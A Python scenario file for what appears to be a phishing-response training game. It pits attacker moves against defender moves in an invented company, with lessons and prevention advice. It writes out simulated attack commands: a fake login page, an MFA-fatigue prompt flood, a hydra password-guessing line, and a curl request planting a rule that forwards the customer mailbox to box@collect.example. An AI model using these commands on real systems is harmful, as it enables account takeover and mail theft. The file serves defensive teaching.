"""Phishing: a fake login page, a second factor worn down by prompts, copied customer mail.

Nothing here sends mail. The company, the sites and the attacker's programs are invented.
"""

from __future__ import annotations

import random
from dataclasses import dataclass, field

from ..engine.scenario import Command, Move, Result, Scenario, Stage, Technique, Vulnerability
from ..engine.world import Side
from .common import NetWorld, block_address, change_address, decoy, join, pick_addresses, show_log

COMPANY = "kestrel.example"
MAIL = f"mail.{COMPANY}"
PAGE = "kestrel-login.example"
SENDERS = ("kestrel-it.example", "kestrel-help.example", "kestrel-desk.example")
STAFF = ("mia", "omar", "lena", "tomas", "priya", "jonas", "ruth", "felix", "ines", "karl", "dana", "yusuf")
ADMIN = "admin@mail01:~$"

# Published figures. docs/development.md names the sources.
GROUP_SIZE = 100
ENTERS_PASSWORD = 0.0157
HAS_SECOND_FACTOR = 0.73
APPROVES_PROMPT = 0.05
REPORTS_EMAIL = 0.20

PAGE_SITE = Technique("T1583.001", "Domains", "Resource Development")
LINK = Technique("T1566.002", "Spearphishing Link", "Initial Access")
CLOUD_LOGIN = Technique("T1078.004", "Cloud Accounts", "Initial Access")
PROMPTS = Technique("T1621", "Multi-Factor Authentication Request Generation", "Credential Access")
FORWARDING = Technique("T1114.003", "Email Forwarding Rule", "Collection")
REMOTE_MAIL = Technique("T1114.002", "Remote Email Collection", "Collection")


@dataclass
class MailWorld(NetWorld):
    # The mail and login servers
    lookalikes_accepted: bool = True
    unknown_sites_open: bool = True
    second_factor_everywhere: bool = False
    simple_prompts: bool = True
    forwarding_allowed: bool = True
    mailbox_open: bool = True
    blocked_senders: set[str] = field(default_factory=set)
    reset: set[str] = field(default_factory=set)
    # A large mailbox takes half as long again to copy.
    large_mailbox: bool = False
    # Whose account the attacker is signed in to right now
    session: str | None = None
    rule_active: bool = False
    # What the attacker has learned
    page_ready: bool = False
    senders: int = 3
    sender_index: int = 0
    sender_refused: bool = False
    mail_refused: bool = False
    page_refused: bool = False
    groups_left: int = 3
    # Accounts whose password was caught, in order, and the ones that need an approval on a phone.
    caught: list[str] = field(default_factory=list)
    protected: set[str] = field(default_factory=set)
    waiting: str | None = None
    given_up: set[str] = field(default_factory=set)
    rule_planted: bool = False
    rule_refused: bool = False
    mailbox_refused: bool = False
    # What the defender has found and not dealt with yet
    known: set[str] = field(default_factory=set)
    rule_found: bool = False

    @property
    def sender(self) -> str:
        return SENDERS[self.sender_index]

    @property
    def target(self) -> str | None:
        """The next account to try."""
        return next((name for name in self.caught if name not in self.given_up), None)

    @property
    def to_reset(self) -> set[str]:
        return self.known - self.reset


def _needs_approval(w: MailWorld, name: str) -> bool:
    return w.second_factor_everywhere or name in w.protected


def _forwards(w: MailWorld) -> bool:
    return w.rule_active and w.forwarding_allowed


def attacker_has_way_in(w: MailWorld) -> bool:
    if _forwards(w):
        return True
    password_enough = any(n not in w.reset and n not in w.given_up and not _needs_approval(w, n) for n in w.caught)
    return w.some_address_gets_in() and (w.session is not None or password_enough)


# Attacker


def _no_answer(w: MailWorld) -> bool:
    return not w.reachable(w.address)


def _closed(text: str) -> Result:
    """What a request shows when the defender has ended the session it needed."""
    return Result(False, [Command(text, "401 Unauthorized: session ended")], "The attacker's session was closed.")


def _emails_stopped(w: MailWorld) -> bool:
    return not (w.lookalikes_accepted and w.unknown_sites_open) or w.sender in w.blocked_senders


def _copy_stopped(w: MailWorld) -> bool:
    # A copy that is already running outlasts a new firewall rule.
    return (_no_answer(w) and not w.connected) or not _inside(w) or not w.mailbox_open


def _start_copy(w: MailWorld) -> None:
    w.connected = True
    w.write_log("login", "mail", f"{w.session} is copying the whole customers mailbox")


def _part_copied(w: MailWorld, share: float) -> tuple[str, str]:
    w.keep_part(share)
    out = f"customers: {w.copied:.0%} of 40212 messages\nconnection closed by {MAIL}"
    return out, f"The attacker had {w.copied:.0%} of the customer mail when the copy was cut off."


def _blocked(w: MailWorld, command: str) -> Result | None:
    return w.connect(command, f"curl: (28) Failed to connect to {MAIL} port 443: Connection timed out")


def _make_page(w: MailWorld, rng: random.Random) -> Result:
    w.page_ready = True
    text = f"cp -r login-copy /var/www/{PAGE}"
    return Result(True, [Command(text)], f"A copy of the company's login page is online at {PAGE}.")


def _send_emails(w: MailWorld, rng: random.Random) -> Result:
    text = f"sendmail -t < invoice-group-{4 - w.groups_left}.eml"
    if not w.lookalikes_accepted or w.sender in w.blocked_senders:
        w.sender_refused = True
        w.mail_refused = not w.lookalikes_accepted
        why = "every sender that imitates the company" if w.mail_refused else w.sender
        return Result(False, [Command(text, "554 5.7.1 Sender address rejected: Access denied")], f"The mail server refuses {why}.")
    w.groups_left -= 1
    w.write_log(
        "reports", "email", f"{round(GROUP_SIZE * REPORTS_EMAIL)} staff reported mail from it@{w.sender}, linking to {PAGE}", address=False
    )
    if not w.unknown_sites_open:
        w.page_refused = True
        return Result(
            False,
            [Command(text, f"{GROUP_SIZE} messages accepted")],
            "The emails arrived, but the company's network does not open the fake page.",
        )
    unused = [name for name in STAFF if name not in w.caught]
    count = min(sum(rng.random() < ENTERS_PASSWORD for _ in range(GROUP_SIZE)), 3, len(unused))
    names = unused[:count]
    w.caught += names
    w.protected |= {name for name in names if rng.random() < HAS_SECOND_FACTOR}
    for name in names:
        w.write_log("visits", "email", f"{name} sent a form to http://{PAGE}/login", address=False)
    out = "\n".join([f"{GROUP_SIZE} messages accepted", *(f"captured: {name} ********" for name in names)])
    if not names:
        return Result(False, [Command(text, out)], f"{GROUP_SIZE} people got the email. Nobody typed a password into the fake page.")
    return Result(True, [Command(text, out)], f"{GROUP_SIZE} people got the email. The fake page caught the password of {join(names)}.")


def _new_sender(w: MailWorld, rng: random.Random) -> Result:
    old = w.sender
    w.sender_index += 1
    w.sender_refused = False
    text = f"sed -i 's/{old}/{w.sender}/' sender.conf"
    return Result(True, [Command(text)], f"The next emails will come from {w.sender}.")


def _sign_in(w: MailWorld, rng: random.Random) -> Result:
    name = w.target
    text = f"curl -u {name} https://{MAIL}/login"
    if failed := _blocked(w, text):
        return failed
    if name in w.reset:
        w.given_up.add(name)
        w.write_log("login", "login", f"Wrong password for {name}")
        return Result(False, [Command(text, "401 Unauthorized: wrong password")], f"{name}'s password has been changed.")
    if _needs_approval(w, name):
        w.waiting = name
        w.write_log("login", "login", f"Password accepted for {name}, approval on the phone still missing")
        out = "202 Accepted: waiting for approval on your phone"
        return Result(False, [Command(text, out)], f"The password is right, but {name}'s phone has to approve the login.")
    w.session = name
    w.write_log("login", "login", f"Login by {name}, password only")
    return Result(
        True, [Command(text, "200 OK\nset-cookie: session=...")], f"The attacker is signed in as {name}. The password alone was enough."
    )


def _send_prompts(w: MailWorld, rng: random.Random) -> Result:
    name = w.waiting
    text = f"push-login --user {name} --repeat 5"
    if failed := _blocked(w, text):
        return failed
    w.waiting = None
    if name in w.reset:
        w.given_up.add(name)
        return Result(False, [Command(text, "401 Unauthorized: wrong password")], f"{name}'s password has been changed.")
    if not w.simple_prompts:
        w.given_up.add(name)
        w.write_log("login", "prompts", f"5 approval requests to {name}, no matching number entered")
        return Result(
            False,
            [Command(text, "enter the number shown on the login page: no answer")],
            "The phone now asks for a number that only the real login page shows.",
        )
    if rng.random() >= APPROVES_PROMPT:
        w.given_up.add(name)
        w.write_log("login", "prompts", f"5 approval requests to {name}, none approved")
        return Result(False, [Command(text, "5 requests sent, 0 approved")], f"{name} ignored every request and stopped looking at them.")
    w.session = name
    w.write_log("login", "prompts", f"5 approval requests to {name}, the last one approved")
    return Result(
        True,
        [Command(text, "5 requests sent, 1 approved\nset-cookie: session=...")],
        f"{name} tapped Approve to make the requests stop. The attacker is signed in.",
    )


def _add_rule(w: MailWorld, rng: random.Random) -> Result:
    text = f'curl -b session https://{MAIL}/rules -d "mailbox=customers&redirect=box@collect.example"'
    if failed := _blocked(w, text):
        return failed
    if not _inside(w):
        return _closed(text)
    if not w.mailbox_open:
        w.mailbox_refused = True
        return Result(False, [Command(text, "403 Forbidden")], f"{w.session} may no longer open the customer mailbox.")
    if not w.forwarding_allowed:
        w.rule_refused = True
        return Result(
            False,
            [Command(text, "403 Forbidden: forwarding outside the company is off")],
            "The mail server does not forward mail outside the company.",
        )
    w.rule_active = w.rule_planted = True
    return Result(True, [Command(text, "201 Created")], "The customer mailbox now sends a copy of its mail to the attacker.")


def _collect(w: MailWorld, rng: random.Random) -> Result:
    text = "ls forwarded/customers"
    if not _forwards(w):
        w.rule_planted = False
        return Result(False, [Command(text, "total 0")], "Nothing more arrives. The forwarding was stopped.")
    w.lost = True
    return Result(
        True, [Command(text, "contracts.mbox  customers.mbox")], "The forwarded copies arrived. The attacker has the customer mail."
    )


def _steal_mail(w: MailWorld, rng: random.Random) -> Result:
    text = "mbsync customers"
    if not w.connected and (failed := _blocked(w, text)):
        return failed
    if not _inside(w):
        return _closed(text)
    if not w.mailbox_open:
        w.mailbox_refused = True
        return Result(False, [Command(text, "NO [NOPERM] Permission denied")], f"{w.session} may no longer open the customer mailbox.")
    w.lost = True
    return Result(True, [Command(text, "customers: 40212 of 40212 messages")], "The attacker has a copy of all the customer mail.")


def _inside(w: MailWorld) -> bool:
    return w.session is not None


def _can_mail(w: MailWorld) -> bool:
    return w.page_ready and w.groups_left > 0 and not (w.mail_refused or w.page_refused)


def _busy(w: MailWorld) -> bool:
    return w.target is not None


ATTACKER_MOVES = (
    Move(
        id="make_page",
        typed=("cp|rsync|scp *login-copy*",),
        side="attacker",
        title="Put up a fake login page",
        seconds=300,
        stage="page",
        technique=PAGE_SITE,
        available=lambda w: not w.page_ready,
        run=_make_page,
        weight=lambda w: 9,
        why="People trust a page that looks like the one they use every morning.",
        next_step="Email the link to the staff.",
        guide="Puts a copy of the company's login page on a similar address. Nobody sees it until an email leads them there.",
        lesson="The page looks real, but its address is wrong. Whatever is typed there goes to the attacker.",
        prevention="Use a password manager. It fills in a password only on the real address.",
    ),
    Move(
        id="send_emails",
        typed=("sendmail|mutt|mail *invoice*",),
        side="attacker",
        alert="Staff are reporting a suspicious email.",
        title="Email the staff",
        seconds=240,
        stage="email",
        technique=LINK,
        vulnerabilities=("lookalike_mail", "unknown_sites"),
        available=lambda w: _can_mail(w) and not w.sender_refused and not _inside(w),
        run=_send_emails,
        stops=_emails_stopped,
        weight=lambda w: 1 if _busy(w) else 9,
        why="I do not need everyone to fall for it. One person is enough.",
        next_step="Sign in before anyone resets the password.",
        guide=(
            f"Sends the link to {GROUP_SIZE} people. Usually one or two type their password, and sometimes nobody does. "
            "Many others report the email. There are only three groups of staff."
        ),
        lesson="Very few people fall for one email, but the attacker sends many and needs only one password.",
        prevention="Hold back mail from addresses that imitate your own, and make reporting a suspicious email easy.",
    ),
    Move(
        id="new_sender",
        typed=("sed|nano|vim|vi|echo *sender.conf*",),
        side="attacker",
        title="Send from another address",
        seconds=120,
        technique=PAGE_SITE,
        available=lambda w: w.sender_refused and _can_mail(w) and w.sender_index + 1 < w.senders and not _inside(w),
        run=_new_sender,
        weight=lambda w: 3 if _busy(w) else 8,
        why="They blocked one sender. I have another name that looks just as real.",
        next_step="Email the next group.",
        guide="Gets past a block on one sender. It does not help if the server refuses every imitation of the company's name.",
        lesson="A similar address costs a few dollars, so blocking one sender only slows the attacker down.",
        prevention="Block the pattern, meaning any new address that resembles yours, and not just one sender.",
    ),
    Move(
        id="sign_in",
        typed=(f"curl -u|--user *{MAIL}*",),
        side="attacker",
        title="Sign in with a caught password",
        seconds=30,
        stage="login",
        technique=CLOUD_LOGIN,
        vulnerabilities=("no_second_factor",),
        available=lambda w: w.can_connect() and not _inside(w) and w.target is not None and w.waiting is None,
        run=_sign_in,
        stops=lambda w: _no_answer(w) or w.target in w.reset,
        weight=lambda w: 9,
        why="I have a password. It works until somebody changes it.",
        next_step="Open the customer mailbox.",
        guide=(
            "Tries the next caught password. It opens a session if the password is enough. If the account has a second "
            "factor, someone must still approve the login on a phone. It fails if the password was reset."
        ),
        lesson="About a quarter of work accounts still open with a password alone. For those, one mistake is enough.",
        prevention="Require a second factor on every account, without exceptions.",
    ),
    Move(
        id="send_prompts",
        typed=("push-login",),
        side="attacker",
        title="Flood the phone with approval requests",
        seconds=120,
        stage="prompts",
        technique=PROMPTS,
        vulnerabilities=("simple_prompts",),
        available=lambda w: w.can_connect() and not _inside(w) and w.waiting is not None,
        run=_send_prompts,
        stops=lambda w: _no_answer(w) or w.waiting in w.reset or not w.simple_prompts,
        weight=lambda w: 8,
        why="If the phone keeps buzzing, they may tap Approve just to make it stop.",
        next_step="Use the session at once if they do.",
        guide=(
            "Asks the person's phone to approve the login again and again. About one person in twenty gives in. "
            "If they do not, this account is of no more use. The login log shows the requests."
        ),
        lesson="This is called MFA fatigue. The person approves a login they did not start, because it is one tap away.",
        prevention="Use number matching or a passkey, so that a login cannot be approved by accident.",
    ),
    Move(
        id="add_rule",
        typed=(f"curl *{MAIL}/rules*",),
        side="attacker",
        title="Forward the mail to yourself",
        seconds=60,
        stage="stay",
        technique=FORWARDING,
        vulnerabilities=("outside_forwarding",),
        available=lambda w: w.can_connect() and _inside(w) and not (w.rule_planted or w.rule_refused or w.mailbox_refused),
        run=_add_rule,
        stops=lambda w: _no_answer(w) or not _inside(w) or not (w.mailbox_open and w.forwarding_allowed),
        weight=lambda w: 12,
        why="A forwarding rule keeps working after they throw me out.",
        next_step="Copy the mailbox, or let the mail come to me.",
        guide=(
            "Makes the customer mailbox send its mail to you, even after the password is reset. The mail takes a "
            "while to arrive. It fails if forwarding outside the company is off."
        ),
        lesson="A password reset does not remove a forwarding rule. The mail keeps leaving until someone finds it.",
        prevention="Do not allow automatic forwarding outside the company.",
    ),
    Move(
        id="steal_mail",
        typed=("mbsync|offlineimap|imapsync *customers*",),
        side="attacker",
        title="Copy the customer mailbox",
        seconds=420,
        stage="mail",
        technique=REMOTE_MAIL,
        vulnerabilities=("open_mailbox",),
        available=lambda w: w.can_connect() and _inside(w) and not w.mailbox_refused,
        run=_steal_mail,
        begins=_start_copy,
        stops=_copy_stopped,
        part=_part_copied,
        size=lambda w: (1.5 if w.large_mailbox else 1) * w.left_to_copy,
        weight=lambda w: 9,
        why="This mailbox is what I came for, and this account can open it.",
        next_step="Leave before anyone looks.",
        guide=(
            "Copies the customer mailbox through the open session, which takes several minutes. It is cut off if the session "
            "is ended or this account may no longer open the mailbox, but what was copied by then is kept."
        ),
        lesson="Every employee could open this mailbox, so any one stolen account was enough.",
        prevention="Give access to a shared mailbox only to the people who work with it.",
    ),
    Move(
        id="collect_forwarded",
        typed=("ls|cat|find|less forwarded*",),
        side="attacker",
        title="Pick up the forwarded mail",
        seconds=360,
        stage="mail",
        technique=FORWARDING,
        available=lambda w: w.rule_planted,
        run=_collect,
        stops=lambda w: not _forwards(w),
        weight=lambda w: 3 if _inside(w) else 9,
        why="The rule may still be sending me everything.",
        next_step="See whether I have it all.",
        guide=(
            "Waits for the mail that the forwarding rule sends and collects it. It needs no session, but the rule must stay "
            "in place and allowed until everything has arrived."
        ),
        lesson="The attacker no longer had to sign in. The company's own mail server delivered the mail.",
        prevention="Check forwarding rules every time you clean up a stolen account.",
    ),
    change_address(lambda w: _inside(w) or w.target is not None),
)


# Defender


def _cmd(text: str, output: str = "") -> Command:
    return Command(text, output, ADMIN)


def _read_reports(w: MailWorld, rng: random.Random) -> Result:
    new = w.read_log("reports")
    text = f'sudo doveadm fetch -u report@{COMPANY} "hdr.from hdr.subject" mailbox INBOX'
    summary = f"Staff reported emails with a link to {PAGE}, which is not ours." if new else "Staff have reported nothing new."
    return Result(bool(new), [_cmd(text, show_log(new))], summary)


def _learn_names(w: MailWorld, texts: list[str]) -> set[str]:
    names = {name for name in w.caught if any(name in text.split() for text in texts)}
    w.known |= names
    return names


def _check_visits(w: MailWorld, rng: random.Random) -> Result:
    new = w.read_log("visits")
    names = _learn_names(w, [e.text for e in new])
    summary = f"{join(names)} typed something into the fake page." if names else "Nobody else has sent anything to the fake page."
    return Result(bool(new), [_cmd(f"sudo grep {PAGE} /var/log/squid/access.log", show_log(new))], summary)


def _read_login_log(w: MailWorld, rng: random.Random) -> Result:
    new = w.read_log("login")
    names = _learn_names(w, [e.text.replace(",", "") for e in new])
    summary = f"Someone outside the office is using {join(names)}'s password." if names else "Only the usual logins from the office."
    return Result(bool(new), [_cmd("sudo journalctl -u keycloak -n 20", show_log(new))], summary)


def _check_rules(w: MailWorld, rng: random.Random) -> Result:
    if w.rule_active:
        w.seen.add("stay")
        w.rule_found = True
    out = 'customers/forward.sieve: redirect :copy "box@collect.example";' if w.rule_active else ""
    summary = "The customer mailbox forwards its mail to a stranger." if w.rule_active else "No rule forwards mail outside the company."
    return Result(w.rule_active, [_cmd("sudo grep -r redirect /var/vmail/sieve", out)], summary)


def _reset_accounts(w: MailWorld, rng: random.Random) -> Result:
    names = sorted(w.to_reset)
    w.reset |= set(names)
    closed = w.session in names
    if closed:
        w.session = None
    commands = [
        command
        for name in names
        for command in (
            _cmd(f"sudo kcadm.sh set-password -r kestrel --username {name} --temporary"),
            _cmd(f"sudo kcadm.sh create users/{name}/logout -r kestrel"),
        )
    ]
    summary = f"The stolen password of {join(names)} no longer works." + (" The attacker's session was closed." if closed else "")
    return Result(True, commands, summary)


def _check_reset(w: MailWorld, text: str) -> str | None:
    if any(name in text for name in w.to_reset):
        return None
    return "Name an account that you have seen in the logs and not reset yet."


def _block_sender(w: MailWorld, rng: random.Random) -> Result:
    w.blocked_senders.add(w.sender)
    text = f'echo "{w.sender} REJECT" | sudo tee -a /etc/postfix/sender_access'
    return Result(True, [_cmd(text, f"{w.sender} REJECT")], f"No more mail from {w.sender} gets in. A similar name still would.")


def _filter_lookalikes(w: MailWorld, rng: random.Random) -> Result:
    w.lookalikes_accepted = False
    return Result(
        True,
        [_cmd('sudo postconf -e "header_checks=regexp:/etc/postfix/lookalikes"'), _cmd("sudo systemctl reload postfix")],
        "Mail from any outside address that imitates the company's name is now refused.",
    )


def _block_page(w: MailWorld, rng: random.Random) -> Result:
    w.unknown_sites_open = False
    rule = "http_access deny new_sites"
    return Result(
        True,
        [_cmd(f'echo "{rule}" | sudo tee /etc/squid/conf.d/new-sites.conf', rule), _cmd("sudo systemctl reload squid")],
        "Staff can no longer open the fake page, or any other site that is only days old.",
    )


def _second_factor(w: MailWorld, rng: random.Random) -> Result:
    w.second_factor_everywhere = True
    text = "sudo kcadm.sh update authentication/required-actions/CONFIGURE_TOTP -r kestrel -s defaultAction=true"
    return Result(True, [_cmd(text)], "Every account now needs a second factor. Open sessions stay open.")


def _number_matching(w: MailWorld, rng: random.Random) -> Result:
    w.simple_prompts = False
    text = "sudo kcadm.sh update authentication/config/push -r kestrel -s config.numberMatching=true"
    return Result(True, [_cmd(text)], "To approve a login, people now type the number shown on the login page.")


def _stop_forwarding(w: MailWorld, rng: random.Random) -> Result:
    w.forwarding_allowed = False
    rule = "sieve_max_redirects = 0"
    return Result(
        True,
        [_cmd(f'echo "{rule}" | sudo tee /etc/dovecot/conf.d/99-forwarding.conf', rule), _cmd("sudo systemctl reload dovecot")],
        "Rules can no longer send mail outside the company, including rules that are already there.",
    )


def _remove_rule(w: MailWorld, rng: random.Random) -> Result:
    w.rule_active = w.rule_found = False
    return Result(
        True, [_cmd("sudo rm /var/vmail/sieve/customers/forward.sieve")], "The attacker's rule is gone. An open session could add it again."
    )


def _restrict_mailbox(w: MailWorld, rng: random.Random) -> Result:
    w.mailbox_open = False
    return Result(
        True,
        [_cmd("sudo doveadm acl delete -u customers INBOX anyone")],
        "Only the sales team can open the customer mailbox now. A forwarding rule would still work.",
    )


DEFENDER_MOVES = (
    Move(
        id="read_reports",
        typed=("doveadm fetch *report*", "cat|less|more|tail|head|grep *report*"),
        side="defender",
        title="Read what staff reported",
        seconds=90,
        available=lambda w: True,
        run=_read_reports,
        weight=lambda w: 8 if "email" not in w.seen else 1,
        why="Staff are often the first to notice something odd.",
        next_step="Find out who fell for it.",
        guide=(
            "Shows suspicious emails that staff reported since the last look, with the sender and the link. It does not "
            "show who fell for one."
        ),
        lesson="About one person in five reports a phishing email. That is usually the earliest warning there is.",
        prevention="Give everyone a report button, and thank the people who use it.",
    ),
    Move(
        id="check_visits",
        typed=("grep|cat|less|more|tail|head *squid/access.log*",),
        side="defender",
        title="See who used the fake page",
        seconds=90,
        available=lambda w: "email" in w.seen,
        run=_check_visits,
        weight=lambda w: 1 if w.to_reset else 5,
        why="The web log tells me whose password is gone.",
        next_step="Reset those accounts.",
        guide="Shows which staff sent something to the fake page since the last look. It does not show whether their password was used.",
        lesson="The web log names the people who typed a password, often before the attacker has used it.",
        prevention="Keep web logs for a few months. You will need them after an incident.",
    ),
    Move(
        id="read_login_log",
        typed=("journalctl -u keycloak*", "journalctl -ukeycloak*", "cat|less|more|tail|head|grep *keycloak*"),
        side="defender",
        title="Read the login log",
        seconds=90,
        available=lambda w: True,
        run=_read_login_log,
        weight=lambda w: 1.5 if w.to_reset else 4,
        why="A login from an unusual place would show up here.",
        next_step="Reset any account that a stranger is using.",
        guide="Shows logins and approval requests from outside since the last look, with the address. It does not show forwarding rules.",
        lesson="A login from a new place, or many approval requests in a minute, is a strong sign of a stolen password.",
        prevention="Raise an alert for logins from new places and for repeated approval requests.",
    ),
    Move(
        id="check_rules",
        typed=("grep|cat|find|ls|less */sieve*",),
        side="defender",
        title="Look for forwarding rules",
        seconds=90,
        available=lambda w: bool(w.seen & {"login", "prompts", "mail"}),
        run=_check_rules,
        weight=lambda w: 1 if w.rule_found else 6,
        why="Intruders like to leave a rule that keeps sending them mail.",
        next_step="Remove any rule nobody recognizes.",
        guide="Shows rules that send mail outside the company. Such a rule keeps working after a password reset.",
        lesson="Forwarding rules are the first thing to check after a mail account was stolen.",
        prevention="Get an alert whenever a rule forwards mail outside the company.",
    ),
    Move(
        id="reset_accounts",
        typed=("kcadm.sh set-password", "kcadm.sh create *logout*"),
        check_typed=_check_reset,
        side="defender",
        title="Reset the stolen accounts and end their sessions",
        seconds=90,
        available=lambda w: bool(w.to_reset),
        run=_reset_accounts,
        weight=lambda w: 9,
        why="These passwords are in the wrong hands. I have to make them useless.",
        next_step="Check what the attacker did while they were in.",
        guide=(
            "Makes the known stolen passwords useless and closes sessions on those accounts. It misses accounts you do "
            "not know about yet, and forwarding rules keep working."
        ),
        lesson="A new password alone is not enough. The old session must be ended too, or the attacker stays signed in.",
        prevention="Practice this, so that a stolen account can be shut within minutes.",
    ),
    Move(
        id="block_sender",
        typed=("echo|printf|tee *sender_access*",),
        side="defender",
        title="Block the sender",
        seconds=60,
        available=lambda w: "email" in w.seen and w.lookalikes_accepted and w.sender not in w.blocked_senders,
        run=_block_sender,
        weight=lambda w: 3,
        why="The next group of staff should not even see this email.",
        next_step="Reset whoever already fell for it.",
        guide=(
            "Refuses more mail from the reported sender. The attacker may switch to another name, and passwords that "
            "were already caught still work."
        ),
        lesson="Blocking the sender protects the people who have not been emailed yet. It does nothing for the ones who have.",
        prevention="Combine it with a filter for every name that resembles yours.",
    ),
    Move(
        id="filter_lookalikes",
        typed=("postconf *header_checks*|*lookalike*",),
        side="defender",
        title="Refuse mail that imitates the company",
        seconds=240,
        vulnerabilities=("lookalike_mail",),
        available=lambda w: "email" in w.seen and w.lookalikes_accepted,
        run=_filter_lookalikes,
        weight=lambda w: 2.5,
        why="They can buy another similar name in a minute. I want to stop all of them.",
        next_step="Reset whoever already fell for it.",
        guide="Refuses mail from every outside address that resembles the company's name. Passwords that were already caught still work.",
        lesson="The filter looks for the trick itself, a name that is almost right, so a new sender does not help the attacker.",
        prevention="Turn on impersonation protection in your mail service from the start.",
    ),
    Move(
        id="block_page",
        typed=("echo|printf|tee *squid/conf.d*",),
        side="defender",
        title="Block brand-new websites",
        seconds=120,
        vulnerabilities=("unknown_sites",),
        available=lambda w: "email" in w.seen and w.unknown_sites_open,
        run=_block_page,
        weight=lambda w: 2.5,
        why="If nobody can open the page, nobody can type a password into it.",
        next_step="Reset whoever already used it.",
        guide="Stops staff from opening the fake page or any other very new site. Passwords that were already caught still work.",
        lesson="Fake login pages are usually only hours or days old, so blocking new sites stops most of them.",
        prevention="Use a web or DNS filter that blocks newly registered addresses.",
    ),
    block_address(ADMIN, lambda w: "The stolen password still works from anywhere else."),
    Move(
        id="second_factor",
        typed=("kcadm.sh update *CONFIGURE_TOTP*",),
        side="defender",
        title="Require a second factor for everyone",
        seconds=300,
        vulnerabilities=("no_second_factor",),
        available=lambda w: bool(w.known) and not w.second_factor_everywhere,
        run=_second_factor,
        weight=lambda w: 2.5,
        why="Some accounts still open with a password alone. That has to end.",
        next_step="Reset the stolen accounts.",
        guide=(
            "Makes every caught password useless by itself. It does not close an open session, and people can still "
            "approve a login by mistake."
        ),
        lesson="With a second factor everywhere, a caught password alone opens nothing.",
        prevention="Turn it on for all accounts, including old ones and shared ones.",
    ),
    Move(
        id="number_matching",
        typed=("kcadm.sh update ~*numbermatching*",),
        side="defender",
        title="Ask for a matching number",
        seconds=180,
        vulnerabilities=("simple_prompts",),
        available=lambda w: "prompts" in w.seen and w.simple_prompts,
        run=_number_matching,
        weight=lambda w: 3,
        why="Nobody should be able to approve a login they did not start.",
        next_step="Reset the account that got the requests.",
        guide=(
            "Makes repeated approval requests useless, because the person must type a number from the login page. It "
            "does not close an open session."
        ),
        lesson="The number appears only where the login was started. A person who did not start it has nothing to type.",
        prevention="Passkeys go one step further, because they do not work on a fake page at all.",
    ),
    Move(
        id="stop_forwarding",
        typed=("echo|printf|tee *dovecot/conf.d*",),
        side="defender",
        title="Turn off forwarding outside the company",
        seconds=90,
        vulnerabilities=("outside_forwarding",),
        available=lambda w: "stay" in w.seen and w.forwarding_allowed,
        run=_stop_forwarding,
        weight=lambda w: 5,
        why="Company mail has no reason to leave by itself.",
        next_step="Delete the rule and close the session.",
        guide="Stops every rule that sends mail outside, including one that is already there. It does not close an open session.",
        lesson="One setting makes every such rule useless, even one that you have not found yet.",
        prevention="Keep this off, and allow single exceptions only when someone asks.",
    ),
    Move(
        id="remove_rule",
        typed=("rm|mv|unlink */sieve*",),
        side="defender",
        title="Delete the forwarding rule",
        seconds=45,
        available=lambda w: w.rule_found,
        run=_remove_rule,
        weight=lambda w: 7,
        why="As long as this rule exists, our mail goes to them.",
        next_step="Make sure nobody can add another.",
        guide="Stops the mail that is leaving now. Someone who is still signed in could add the rule again.",
        lesson="Removing the rule stops the leak. Mail that has already been forwarded cannot be called back.",
        prevention="Review all rules on shared mailboxes regularly.",
    ),
    Move(
        id="restrict_mailbox",
        typed=("doveadm acl delete|remove|set",),
        side="defender",
        title="Limit who can open the customer mailbox",
        seconds=90,
        vulnerabilities=("open_mailbox",),
        available=lambda w: bool(w.seen & {"login", "prompts", "mail"}) and w.mailbox_open,
        run=_restrict_mailbox,
        weight=lambda w: 3,
        why="Not every account in the company needs this mailbox.",
        next_step="Get the attacker out.",
        guide="Stops the stolen account from opening the customer mailbox, even while it is signed in. It does not stop a forwarding rule.",
        lesson="With fewer people allowed in, most stolen accounts are of no use to the attacker.",
        prevention="Review who can open shared mailboxes twice a year.",
    ),
)

DECOYS = (
    decoy(
        id="guess_passwords",
        side="attacker",
        title="Guess the boss's password",
        command=f"hydra -l director -P wordlist.txt https-get://{MAIL}/login",
        output="[STATUS] attack finished\n0 of 1 target completed, 0 valid password found",
        summary="The account locks for an hour after five wrong tries.",
        lesson="Guessing is slow and noisy. Asking people for their password with a fake page works better.",
        typed=("hydra|medusa|ncrack *",),
        seconds=600,
    ),
    decoy(
        id="scan_mail_server",
        side="attacker",
        title="Scan the mail server",
        command=f"nmap -sV {MAIL}",
        output="25/tcp  open  smtp\n443/tcp open  https\nNot shown: 998 filtered ports",
        summary="The server is up to date and gives nothing away.",
        lesson="In this attack the way in is a person, not a hole in the server.",
        typed=("nmap *",),
        seconds=300,
    ),
    decoy(
        id="ask_nicely",
        side="attacker",
        title="Ask the help desk for a password",
        command=f'echo "I forgot my password" | mail -s "Help" helpdesk@{COMPANY}',
        output="message sent",
        summary="The help desk wants to call back on the number they have on file.",
        lesson="A call back to a known number stops this trick. It has worked against companies that skip that step.",
        typed=("mail *helpdesk*", "echo|printf mail *helpdesk*"),
    ),
    decoy(
        id="restart_mail",
        side="defender",
        title="Restart the mail server",
        command="sudo systemctl restart postfix",
        output="",
        summary="Mail is running again. The stolen passwords still work.",
        lesson="The mail server did nothing wrong, so a restart changes nothing.",
        typed=("systemctl|service restart *", "reboot"),
        prompt=ADMIN,
    ),
    decoy(
        id="warn_staff",
        side="defender",
        title="Remind everyone to be careful",
        command=f'echo "Please watch out for strange emails" | mail -s "Reminder" all@{COMPANY}',
        output="message sent",
        summary="Everyone has been reminded. The passwords that are already gone stay gone.",
        lesson="A reminder may help next time. It does not take a stolen password back.",
        typed=("mail *", "echo|printf mail"),
        prompt=ADMIN,
    ),
    decoy(
        id="scan_viruses",
        side="defender",
        title="Scan the mail server for viruses",
        command="sudo clamscan -r /var/vmail",
        output="Infected files: 0",
        summary="No viruses were found.",
        lesson="The email held only a link. There was no file for a virus scanner to find.",
        typed=("clamscan|clamdscan *",),
        prompt=ADMIN,
        seconds=900,
    ),
)


def situation(w: MailWorld, side: Side) -> list[str]:
    if side == "defender":
        found = [
            ("email" in w.seen, f"Staff received fake emails with a link to {PAGE}."),
            (bool(w.to_reset), f"Stolen and not reset yet: {join(w.to_reset)}."),
            (bool(w.reset), f"You reset {join(w.reset)}."),
            ("prompts" in w.seen, "Someone sent a series of approval requests to a phone."),
            ("mail" in w.seen, "A stolen account was used to copy the customer mailbox."),
            (w.rule_found, "A rule forwards the customer mailbox to a stranger."),
            (bool(w.blocked_senders), f"You refuse mail from {join(w.blocked_senders)}."),
            (not w.lookalikes_accepted, "Mail that imitates the company's name is refused."),
            (not w.unknown_sites_open, "Staff cannot open brand-new websites."),
